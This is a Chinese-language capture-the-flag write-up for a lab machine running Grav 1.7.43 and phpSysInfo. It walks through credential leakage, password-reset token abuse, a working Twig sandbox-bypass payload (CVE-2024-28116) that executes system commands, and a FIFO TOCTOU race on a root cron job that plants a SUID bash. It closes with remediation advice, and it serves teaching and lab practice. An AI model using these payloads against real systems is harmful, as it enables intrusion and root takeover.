# Race — Writeup

> 适用于当前 TryToPwn Race 镜像。目标栈：Ubuntu 22.04、Apache/PHP 8.1、Grav 1.7.43、phpSysInfo 3.3.4。本文按玩家实际发现顺序组织，不包含 Flag 答案。
>
> 上游参考：<https://0xdf.gitlab.io/2025/09/02/htb-race.html>  
> Web 专项 Challenge 与独立题解：[`Race Web`](../race-web/Race%20Web.md) · [`Race Web Writeup`](../race-web/writeup.md)

## 1. 侦察与 Web 服务发现

先确认开放服务和版本：

```bash
nmap -sC -sV -p- "$TARGET"
```

重点关注 HTTP 和 SSH。访问网站首页，观察页面跳转、Cookie 和站点目录。Grav 常见路径为 `/racers/`，管理入口为 `/racers/admin/`。

对 Web 根目录做一次非递归枚举，留意系统信息页面：

```bash
feroxbuster -u "http://$TARGET" -x php -n
```

发现 `/phpsysinfo/` 后，访问时会遇到 HTTP Basic Authentication。

## 2. phpSysInfo 进程列表泄露凭据

先尝试站点暴露的默认 Basic Auth 凭据：

- Username: `admin`
- Password: `admin`

进入 phpSysInfo 后，打开 Process Tree。观察 cron 及其子进程，可以发现周期性执行的 SFTP 备份命令。curl 的 `-u` 参数包含备份账户凭据。

不要把该凭据误认为 SSH 密码；它用于下一步的 Grav 管理后台登录。

## 3. 登录 Grav 并导出站点备份

进入：

```text
/racers/admin/
```

使用进程列表中发现的备份凭据登录。该账户权限受限，但拥有 Maintenance 权限，可以访问 Tools 中的站点备份功能。

执行一次原生 Grav Backup 并下载归档。解压后重点检查：

```text
user/accounts/
```

其中包含 `admin.yaml`、`backup.yaml` 和 `patrick.yaml`。Grav 使用文件保存账户资料，账户 YAML 中包含权限、密码哈希以及可能存在的密码重置状态。

备份账户本身权限有限；继续检查 Patrick 账户的权限配置和 reset 字段。

## 4. 利用原生密码重置流程取得 Patrick 账户

旧备份中的 reset token 可能已经过期，不能直接复用。

在独立的未认证会话中访问：

```text
/racers/admin/forgot
```

提交 Patrick 的用户名。当前靶机未配置可用的邮件发送服务，因此页面可能提示邮件发送失败；关键在于 Grav 原生 Forgot Password 控制器已经生成并保存新的 reset token。

重新使用 backup 账户进入 Tools，再生成第二份原生备份。下载并检查最新归档中的：

```text
user/accounts/patrick.yaml
```

读取新的 `reset` 值。它由 token 和过期时间组成，token 有效期约一小时。使用归档中的 token 构造 Grav Admin 密码重置路径：

```text
/racers/admin/reset/u/patrick/<TOKEN>
```

设置符合站点密码策略的新密码，然后以 Patrick 登录。Patrick 拥有页面编辑权限，但不是完整系统管理员。

## 5. Grav Twig Sandbox Bypass — www-data

Grav 1.7.43 受 CVE-2024-28116 影响。具有页面编辑权限的用户可以在页面模板处理中绕过 Twig sandbox。

在 Grav Admin 的 Pages 中创建一个启用 Twig 处理的新页面，将以下验证内容放入页面：

```twig
{% set arr = {'1':'system', '2':'foo'} %}
{{ var_dump(grav.twig.twig_vars['config'].set('system.twig.safe_functions', arr)) }}
{{ system('id') }}
```

访问新页面，确认命令以 Web 服务账户执行。当前镜像的 CI 使用相同漏洞路径验证了 `www-data` 上下文。

获得命令执行后，可将页面中的验证命令替换为自己的交互式 Shell 载荷。不要把测试专用页面或 CI 载荷留在正式镜像中。

## 6. 从备份脚本切换到 max

在 Web 服务账户下枚举本地用户和可读目录：

```bash
getent passwd
ls -la /home/max
ls -la /usr/local/share/race-scripts
```

`/home/max/race-scripts` 指向：

```text
/usr/local/share/race-scripts
```

检查 `offsite-backup.sh`。脚本注释保留了 max 的 SSH 密码。使用该凭据通过 SSH 登录 max，并读取 User Flag：

```bash
ssh max@"$TARGET"
id
cat ~/user.txt
```

max 属于 `racers` 组。该组对备份脚本目录具有写入能力，这是后续提权的关键。

## 7. 分析 root 定时任务与脚本校验

检查 root 定时任务及其调用的脚本：

```bash
cat /usr/local/bin/secure-cron-runner.sh
find /usr/local/share/race-scripts -group racers -ls
```

runner 每分钟执行。它先对 `/usr/local/share/race-scripts/offsite-backup.sh` 计算 MD5，只有摘要匹配时才执行该路径。

问题在于校验和执行是两个独立的路径操作：程序校验完文件后，并没有保证执行时路径仍然指向同一个文件对象。

## 8. 使用 FIFO 触发 TOCTOU

先在原脚本路径创建命名管道：

```bash
cd /usr/local/share/race-scripts
rm -f offsite-backup.sh
mkfifo offsite-backup.sh
```

等待 root cron runner 下一次执行。当它调用 md5sum 读取 FIFO 时，读取会阻塞。可以通过进程列表观察是否出现针对该路径的 md5sum 进程。

在另一个终端中，将 FIFO 改名，再在原路径放置恶意脚本：

```bash
mv offsite-backup.sh pipe
cat > offsite-backup.sh <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/race-root-check
chmod 4755 /tmp/race-root-check
EOF
chmod 0755 offsite-backup.sh
```

随后将合法备份脚本内容写入仍被 md5sum 持有的 FIFO：

```bash
cat /usr/local/share/race-scripts/backup/offsite-backup.sh > pipe
```

md5sum 读取到的仍是合法脚本内容，因此摘要校验通过；runner 随后重新按原路径执行时，路径已经指向替换后的脚本。该脚本以 root 身份执行并生成 SUID Bash。

验证权限并取得 root：

```bash
/tmp/race-root-check -p
id
cat /root/root.txt
```

## 漏洞根因与修复建议

- **信息泄露：** 不应让低权限用户访问包含敏感命令行参数的系统进程列表；避免在命令行参数中传递密码。
- **备份账户权限：** 备份功能应遵循最小权限，导出文件不应暴露其他高权限账户的恢复材料。
- **密码重置：** Token 不应被低权限备份功能读取；重置流程应正确保护 Token，并配置可靠的邮件投递。
- **Twig SSTI：** 升级到已修复版本，并限制可编辑用户能够提交的模板内容。
- **TOCTOU：** 不要先校验可被其他用户修改的路径、随后再按路径执行。应使用安全的文件描述符/不可变对象完成校验与执行，并避免在可写目录中存放 root 执行的脚本。

## 验证状态

Ubuntu 22.04 的版本化发布验证已通过：User/Root Flag 1.0.0 已同步到镜像与 Challenge，完整路径覆盖真实 Grav 备份/重置、Twig RCE、SSH max 和 FIFO/TOCTOU Root。
